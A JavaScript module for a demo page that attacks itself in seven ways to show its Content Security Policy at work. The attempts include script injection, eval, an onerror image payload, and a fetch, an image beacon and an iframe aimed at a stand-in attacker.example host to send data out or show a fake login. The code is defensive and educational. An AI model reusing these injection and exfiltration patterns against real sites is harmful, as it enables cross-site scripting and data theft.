import { $, h, fill } from './dom.js';
import { note } from './notes.js';

/* These are real attempts against this page, not a replay. attacker.example is a reserved name
   that can never exist, so nothing goes anywhere even in a browser that lets one through. */
const EVIL = 'https://attacker.example';
const trash = () => { const d = h('div', { hidden: true }); document.body.append(d); return d; };
const TRY = [
  ['Slip a script into the page', 'The classic. A comment box that forgets to clean what people type.', d => { const s = h('script'); s.append('globalThis.jhOwned = true'); d.append(s); if (globalThis.jhOwned) return 'open'; }],
  ['Load code from another site', 'How a hijacked library or ad reaches everyone at once.', d => { const s = h('script'); s.src = `${EVIL}/x.js`; d.append(s); }],
  ['Turn text into code', 'Hand the browser a string and ask it to run it.', () => { (0, eval)('globalThis.jhOwned = true'); return 'open'; }],
  ['Inject HTML with a trap in it', 'An image that fails on purpose and runs code when it does.', d => { d.innerHTML = '<img src onerror="globalThis.jhOwned = true">'; }],
  ['Send your data somewhere else', 'What a successful attack does next.', () => fetch(`${EVIL}/collect`, { method: 'POST', body: 'nothing real' })],
  ['Smuggle data out in an image', 'The same theft, dressed as a picture.', d => { d.append(h('img', { src: `${EVIL}/pixel.png?d=nothing-real`, alt: '' })); }],
  ['Put a fake login over the page', 'A frame from another site, made to look like this one.', d => { d.append(h('iframe', { src: `${EVIL}/login`, title: 'attack test' })); }],
];
const PLAIN = { 'script-src': 'scripts', 'script-src-elem': 'scripts', 'script-src-attr': 'scripts', 'connect-src': 'connections', 'img-src': 'images', 'frame-src': 'frames', 'require-trusted-types-for': 'raw HTML' };

/** Runs one attempt and reports what the browser did: which directive stopped it, or null if none did. */
async function attempt(fn) {
  const box = trash(); let hit = null;
  const heard = e => { hit ??= e.effectiveDirective || e.violatedDirective; };
  document.addEventListener('securitypolicyviolation', heard);
  let threw = false;
  try { await Promise.race([fn(box), new Promise(r => setTimeout(r, 700))]); } catch { threw = true; }
  for (let i = 0; i < 10 && !hit; i++) await new Promise(r => setTimeout(r, 40));
  document.removeEventListener('securitypolicyviolation', heard);
  box.remove();
  const ran = globalThis.jhOwned === true; delete globalThis.jhOwned;
  return { blocked: !!hit && !ran, by: hit, threw };
}

export let attackPage = () => {};

export default function start() {
  const rows = TRY.map(([name, why]) => h('li', null, h('div', null, h('b', null, name), h('span', null, why)), h('span', { class: 'res' }, 'Not tried')));
  fill($('attempts'), rows);
  let policy = [];
  const header = () => fill($('headers'), policy.length ? policy.map(d => h('li', { 'data-d': d.split(' ')[0] }, d)) : h('li', null, 'This copy of the page is served without a policy.'));
  const loaded = fetch('/', { method: 'HEAD' }).then(r => { policy = (r.headers.get('content-security-policy') || '').split(';').map(s => s.trim()).filter(Boolean); header(); }).catch(header);

  attackPage = $('attackRun').onclick = async () => {
    const b = $('attackRun'); if (b.disabled) return; b.disabled = true; await loaded;
    for (const r of rows) { r.className = ''; r.lastChild.textContent = 'Waiting'; }
    let blocked = 0;
    for (const [i, [, , fn]] of TRY.entries()) {
      rows[i].lastChild.textContent = 'Trying';
      const { blocked: ok, by } = await attempt(fn);
      if (ok) blocked++;
      rows[i].className = ok ? 'ok' : 'no';
      rows[i].lastChild.textContent = ok ? `Blocked: ${by}` : 'Not blocked';
      const want = policy.some(d => d.startsWith(`${by} `)) ? by : by?.startsWith('script-src') ? 'script-src' : by ? 'default-src' : '';
      for (const li of $('headers').children) li.classList.toggle('hot', ok && li.dataset.d === want);
      await new Promise(r => setTimeout(r, 260));
    }
    const v = $('attackVerdict');
    v.className = `verdict ${blocked === TRY.length ? 'good' : 'bad'}`;
    v.textContent = blocked === TRY.length ? 'Seven real attempts, seven refusals. Your browser did the blocking, on this page’s orders.' : policy.length ? `${blocked} of ${TRY.length} blocked. Your browser doesn’t support every rule this page sends.` : `${blocked} of ${TRY.length} blocked. There is no policy on this copy.`;
    note('attack', `Attacked this page ${TRY.length} ways. The browser blocked ${blocked}.`);
    b.disabled = false; b.textContent = 'Attack it again';
  };
}
